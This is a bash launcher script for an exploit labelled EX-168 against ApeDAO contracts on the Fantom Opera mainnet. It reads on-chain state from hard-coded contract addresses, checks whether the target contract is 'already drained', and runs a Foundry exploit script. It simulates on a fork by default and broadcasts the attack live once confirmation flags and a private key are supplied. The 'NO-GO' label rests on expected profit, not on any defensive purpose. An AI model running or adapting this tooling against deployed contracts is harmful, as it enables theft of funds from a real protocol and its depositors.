#!/usr/bin/env bash
# EX-168 ApeDAO (Fantom Opera, chain id 250) guarded launcher — NO-GO package.
# Default = DRY-RUN simulation against RPC_URL (no key required; uses vm.prank from STAKER_ADDRESS).
# Live broadcast requires --broadcast AND CONFIRM_BROADCAST=YES AND CONFIRM_NO_GO_OVERRIDE=YES
# AND PRIVATE_KEY env (must derive to the existing staker address; never stored here).
set -euo pipefail
cd "$(dirname "$0")"
: "${RPC_URL:=https://fantom.drpc.org}"
: "${STAKER_ADDRESS:=0x149C4d3976a8901Af1c61F95409E109dCcDE5E27}"
: "${BENEFICIARY:=$STAKER_ADDRESS}"
export RPC_URL STAKER_ADDRESS BENEFICIARY

MODE="dry-run"; BLOCK=""
if [[ "${1:-}" == "--broadcast" ]]; then MODE="broadcast"; shift || true
elif [[ "${1:-}" == "--dry-run" ]]; then shift || true; fi
if [[ $# -gt 0 && "${1:-}" =~ ^[0-9]+$ ]]; then BLOCK="$1"; fi

CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
[[ "$CHAIN_ID" == "250" ]] || { echo "ABORT: RPC_URL chain id is $CHAIN_ID, expected 250" >&2; exit 2; }

MC3=0xe3AddfE4194062bD2C8011a3E51322887236871d
VAPE=0x6A2d140f66FBf1B910ec45c4cF17F9f21b195a77
PAIR1=0xf3C758DE02870E7e1bf6A7FF1cCaC7fCb0AdAf33
PAIR2=0x2b4C76D0dc16BE1C31D4C1DC53bF9B45987Fc75c
USERINFO="$(cast call "$MC3" 'userInfo(uint256,address)(uint256,uint256)' 1 "$STAKER_ADDRESS" --rpc-url "$RPC_URL" | head -n1 | awk '{print $1}')"
PENDING="$(cast call "$MC3" 'pendingRewards(uint256,address)(uint256)' 1 "$STAKER_ADDRESS" --rpc-url "$RPC_URL" | head -n1 | awk '{print $1}')"
MCBAL="$(cast call "$VAPE" 'balanceOf(address)(uint256)' "$MC3" --rpc-url "$RPC_URL" | head -n1 | awk '{print $1}')"
python3 -c "import sys; sys.exit(0 if int('$USERINFO')>0 and int('$PENDING')>0 and int('$MCBAL')>0 else 1)" || { echo "ABORT: staker has no existing position/pending or MC3 already drained (userInfo=$USERINFO pending=$PENDING mcBal=$MCBAL)" >&2; exit 2; }
RES1="$(cast call "$PAIR1" 'getReserves()(uint112,uint112,uint32)' --rpc-url "$RPC_URL")"
RES2="$(cast call "$PAIR2" 'getReserves()(uint112,uint112,uint32)' --rpc-url "$RPC_URL")"
echo "Preflight OK: chain=250 staker=$STAKER_ADDRESS userInfo=$USERINFO pending=$PENDING mcVapeBal=$MCBAL"
echo "Pairs: vAPE/WFTM=$RES1 ; WFTM/USDC=$RES2"

if [[ "$MODE" == "broadcast" ]]; then
  [[ "${CONFIRM_BROADCAST:-}" == "YES" ]] || { echo "ABORT: live broadcast requires CONFIRM_BROADCAST=YES" >&2; exit 2; }
  [[ "${CONFIRM_NO_GO_OVERRIDE:-}" == "YES" ]] || { echo "ABORT: EX-168 is NO-GO (existing staker key gate + net <\$5); set CONFIRM_NO_GO_OVERRIDE=YES only if you intentionally control a staker EOA" >&2; exit 2; }
  [[ -n "${PRIVATE_KEY:-}" ]] || { echo "ABORT: PRIVATE_KEY env required (must derive to STAKER_ADDRESS)" >&2; exit 2; }
  echo "LIVE BROADCAST MODE (NO-GO override): keys read from env only."
  forge script script/Exploit.s.sol:Exploit --rpc-url "$RPC_URL" --broadcast --slow -vvvv
else
  echo "DRY-RUN MODE: simulating on RPC_URL fork; no transaction will be broadcast."
  ARGS=(--rpc-url "$RPC_URL")
  if [[ -n "$BLOCK" ]]; then ARGS+=(--fork-block-number "$BLOCK"); fi
  forge script script/Exploit.s.sol:Exploit "${ARGS[@]}" -vv
fi
